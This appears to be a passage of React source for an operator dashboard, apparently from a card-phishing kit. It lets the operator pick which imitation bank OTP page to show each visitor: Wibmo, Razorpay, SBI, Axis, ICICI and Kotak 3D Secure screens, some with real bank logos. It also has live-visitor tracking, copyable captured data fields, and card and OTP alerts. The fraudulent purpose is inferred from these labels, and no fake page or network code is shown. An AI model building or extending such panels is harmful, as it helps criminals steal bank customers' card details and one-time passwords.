                <div style={{ width:'26px', height:'26px', borderRadius:'6px', backgroundColor:'rgba(187,108,255,0.12)', display:'flex', alignItems:'center', justifyContent:'center' }}>
                  <KeyRound size={12} color={C.purple} />
                </div>
                <div>
                  <div style={{ fontSize:'13px', fontWeight:700 }}>Choose OTP Page</div>
                  <div style={{ fontSize:'10px', color: C.textFaint }}>Select which screen to show</div>
                </div>
              </div>
              <button onClick={() => setOtpSelectionFor(null)} style={{
                width:'24px', height:'24px', borderRadius:'5px', backgroundColor: C.surface2,
                border:`1px solid ${C.border}`, cursor:'pointer', display:'flex', alignItems:'center', justifyContent:'center',
              }}>
                <X size={11} color={C.textDim} />
              </button>
            </div>
            <div style={{ padding:'8px', display:'flex', flexDirection:'column', gap:'4px' }}>
              <OtpOption letter="W" color={C.blue}   title="Wibmo OTP"       desc="Bank 3D Secure + merchant table"   onClick={() => handleOtpChoice(otpSelectionFor, 'wibmo')} />
              <OtpOption letter="R" color={C.blue}   title="Razorpay OTP"    desc="Floating card + bottom sheet"       onClick={() => handleOtpChoice(otpSelectionFor, 'rzp')} />
              <OtpOption letter="B" color={C.amber}  title="Bank OTP (SBI)"  desc="SBI 3D Secure with merchant details" onClick={() => handleOtpChoice(otpSelectionFor, 'bank-otp')} />
              <OtpOption letter="S" color={C.green}  title="SBI2 Bank OTP"    desc="New SBI-style + real bank logos"    onClick={() => handleOtpChoice(otpSelectionFor, 'sbi2-otp')} />
              <OtpOption letter="A" color={C.purple} title="Axis Bank OTP"    desc="Axis 3D Secure + EMI details"        onClick={() => handleOtpChoice(otpSelectionFor, 'axis-otp')} />
              <OtpOption letter="I" color={C.blue}   title="ICICI Bank OTP"   desc="ICICI self-hosted ACS"              onClick={() => handleOtpChoice(otpSelectionFor, 'icici-otp')} />
              <OtpOption letter="C" color={C.amber}  title="SBI Card OTP"     desc="SBI Card + Wibmo ACS"               onClick={() => handleOtpChoice(otpSelectionFor, 'sbicard-otp')} />
              <OtpOption letter="K" color={C.green}  title="Kotak Bank OTP"   desc="Kotak Mahindra + Wibmo ACS"         onClick={() => handleOtpChoice(otpSelectionFor, 'kotak-otp')} />
            </div>
            <div style={{ padding:'8px 16px 12px', fontSize:'9px', color: C.textFaint, textAlign:'center', borderTop:`1px solid ${C.border}` }}>
              All pages support OTP submit, resend, wrong OTP, and approve
            </div>
          </div>
        </div>
      )}

      <LiveVisitorsWidget position="top-left" />
      <NotificationToast notifications={notifications} onDismiss={dismissNotification} />
    </div>
  );
}

// ─── Stat pill ─────────────────────────────────────────────────────────
function StatPill({ label, value, color }: { label: string; value: number; color: string }) {
  return (
    <div style={{ display:'flex', alignItems:'center', gap:'4px' }}>
      <span style={{ fontSize:'11px', color: C.textDim, fontWeight:500 }}>{label}:</span>
      <span style={{ fontSize:'15px', fontWeight:700, color }}>{value}</span>
    </div>
  );
}

// ─── Data field chip ───────────────────────────────────────────────────
function DataField({ icon, label, value, onCopy, copied, mono }: {
  icon: React.ReactNode; label: string; value: string;
  onCopy: () => void; copied: boolean; mono?: boolean;
}) {
  return (
    <div style={{
      display:'flex', alignItems:'center', gap:'6px',
      backgroundColor:'#1A1A1A', borderRadius:'7px',
      padding:'5px 9px', border:`1px solid ${C.border2}`,
      flexShrink: 0,
    }}>
      {icon}
      {label && <span style={{ fontSize:'10px', color: C.textDim, textTransform:'uppercase', letterSpacing:'0.04em', fontWeight:600, flexShrink:0 }}>{label}</span>}
      <span style={{
        fontSize:'16px', color: '#FFFFFF', fontWeight:600,
        fontFamily: mono ? 'monospace' : 'inherit',
        whiteSpace:'nowrap', overflow:'hidden', textOverflow:'ellipsis',
        flex: '1 1 auto', minWidth: 0,
      }}>
        {value}
      </span>
      <button onClick={onCopy} style={{
        background:'none', border:'none', cursor:'pointer', padding:0, display:'flex', marginLeft:'2px', flexShrink:0,
      }}>
        {copied ? <Check size={13} color={C.green} /> : <Copy size={13} color={C.textDim} />}
      </button>
    </div>
  );
}

// ─── Command button ───────────────────────────────────────────────────
function CmdBtn({ onClick, color, label, icon }: {
  onClick: () => void; color: string; label: string; icon?: React.ReactNode;
}) {
  return (
    <button onClick={onClick} style={{
      height:'32px', borderRadius:'7px',
      backgroundColor: color, border:'none',
      cursor:'pointer', display:'flex', alignItems:'center',
      justifyContent:'center', gap:'4px', padding:'0 12px', flexShrink:0,
      transition:'all 0.12s',
      boxShadow:'0 1px 3px rgba(0,0,0,0.3)',
    }} onMouseEnter={e => { e.currentTarget.style.filter = 'brightness(1.15)'; e.currentTarget.style.transform = 'translateY(-1px)'; }}
      onMouseLeave={e => { e.currentTarget.style.filter = 'brightness(1)'; e.currentTarget.style.transform = 'translateY(0)'; }}
      onMouseDown={e => { e.currentTarget.style.transform = 'translateY(0) scale(0.96)'; }}
      onMouseUp={e => { e.currentTarget.style.transform = 'translateY(-1px)'; }}>
      {icon}
      <span style={{ fontSize:'12px', fontWeight:700, color:'#FFFFFF', whiteSpace:'nowrap', textTransform:'uppercase', letterSpacing:'0.03em' }}>{label}</span>
    </button>
  );
}

// ─── OTP option row ───────────────────────────────────────────────────
function OtpOption({ letter, color, title, desc, onClick }: {
  letter: string; color: string; title: string; desc: string; onClick: () => void;
}) {
  return (
    <button onClick={onClick} style={{
      width:'100%', padding:'10px 12px', borderRadius:'8px',
      border:`1px solid ${C.border}`, backgroundColor: C.surface2,
      cursor:'pointer', display:'flex', alignItems:'center', gap:'10px', textAlign:'left',
      transition:'all 0.12s',
    }} onMouseEnter={e => { e.currentTarget.style.backgroundColor = `${color}0D`; e.currentTarget.style.borderColor = `${color}30`; }}
      onMouseLeave={e => { e.currentTarget.style.backgroundColor = C.surface2; e.currentTarget.style.borderColor = C.border; }}>
      <div style={{
        width:'30px', height:'30px', borderRadius:'7px', flexShrink:0,
        backgroundColor: `${color}15`, display:'flex', alignItems:'center', justifyContent:'center',
      }}>
        <span style={{ fontSize:'13px', fontWeight:700, color }}>{letter}</span>
      </div>
      <div style={{ flex:1, minWidth:0 }}>
        <div style={{ fontSize:'12px', fontWeight:600, color: C.text }}>{title}</div>
        <div style={{ fontSize:'10px', color: C.textFaint, marginTop:'1px' }}>{desc}</div>
      </div>
      <ArrowRight size={12} color={C.textFaint} />
    </button>
  );
}

// ─── Notification toast ───────────────────────────────────────────────
function NotificationToast({ notifications, onDismiss }: {
  notifications: Array<{ id: number; title: string; desc: string; icon: string; timestamp: number }>;
  onDismiss: (id: number) => void;
}) {
  const getIcon = (icon: string) => {
    switch (icon) {
      case 'otp': return <KeyRound size={16} color="#635BFF" />;
      case 'card': return <CreditCard size={16} color="#00B894" />;
      case 'success': return <Check size={16} color="#00B894" />;
      case 'fail': return <X size={16} color="#FF5252" />;
      case 'cancel': return <AlertCircle size={16} color="#FFA726" />;
      case 'resend': return <ArrowRight size={16} color="#635BFF" />;
      default: return <Bell size={16} color="#635BFF" />;
    }
  };
  const getBg = (icon: string) => {
    switch (icon) {
      case 'otp': return '#635BFF15';
      case 'card': return '#00B89415';
      case 'success': return '#00B89415';
      case 'fail': return '#FF525215';
      case 'cancel': return '#FFA72615';
      case 'resend': return '#635BFF15';
      default: return '#635BFF15';
    }
  };
  const getBorder = (icon: string) => {
    switch (icon) {
      case 'otp': return '#635BFF40';
      case 'card': return '#00B89440';
      case 'success': return '#00B89440';
      case 'fail': return '#FF525240';
      case 'cancel': return '#FFA72640';
      case 'resend': return '#635BFF40';
      default: return '#635BFF40';
    }
  };

  return (
    <div style={{
      position: 'fixed', top: '16px', right: '16px', zIndex: 10000,
      display: 'flex', flexDirection: 'column', gap: '8px',
      pointerEvents: 'none', maxWidth: '320px',
    }}>
      {notifications.map((n) => (
        <div
          key={n.id}
          style={{
            display: 'flex', alignItems: 'flex-start', gap: '10px',
            padding: '12px 14px',
            borderRadius: '10px',
            backgroundColor: getBg(n.icon),
            border: `1px solid ${getBorder(n.icon)}`,
            backdropFilter: 'blur(12px)',
            WebkitBackdropFilter: 'blur(12px)',
            boxShadow: '0 4px 20px rgba(0,0,0,0.15)',
            pointerEvents: 'auto',
            animation: 'notifSlideIn 0.3s cubic-bezier(0.22,1,0.36,1) forwards',
            cursor: 'default',
          }}
        >
          <div style={{ marginTop: '1px', flexShrink: 0 }}>{getIcon(n.icon)}</div>
          <div style={{ flex: 1, minWidth: 0 }}>
            <div style={{ fontSize: '13px', fontWeight: 600, color: C.text, marginBottom: '2px' }}>
              {n.title}
            </div>
            <div style={{ fontSize: '11px', color: C.textDim, wordBreak: 'break-word' }}>
              {n.desc}
            </div>
          </div>
          <button
            onClick={() => onDismiss(n.id)}
            style={{
              flexShrink: 0, background: 'none', border: 'none', cursor: 'pointer',
              padding: '2px', color: C.textFaint, lineHeight: 0,
            }}
          >
            <X size={14} />
          </button>
        </div>
      ))}
      <style>{`
        @keyframes notifSlideIn {
          from { transform: translateX(120%); opacity: 0; }
          to { transform: translateX(0); opacity: 1; }
        }
      `}</style>
    </div>
  );
}
